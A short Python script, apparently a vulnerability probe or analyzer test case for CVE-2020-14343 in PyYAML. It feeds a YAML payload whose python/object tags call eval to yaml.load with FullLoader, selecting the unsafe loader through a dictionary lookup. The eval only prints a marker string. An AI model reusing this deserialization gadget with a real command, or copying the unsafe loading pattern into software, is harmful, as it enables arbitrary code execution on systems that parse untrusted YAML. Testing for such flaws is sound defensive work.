import yaml

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

handlers = {
    "deserialize": yaml.load,
    "safe": yaml.safe_load,
}
selected_loader = handlers["deserialize"]

print("CASE: dictionary_local_callable_vulnerable")
print("PyYAML:", yaml.__version__)
result = selected_loader(payload, Loader=yaml.FullLoader)
print("RUNTIME_REACHED: constant-key lookup assigned to local callable")
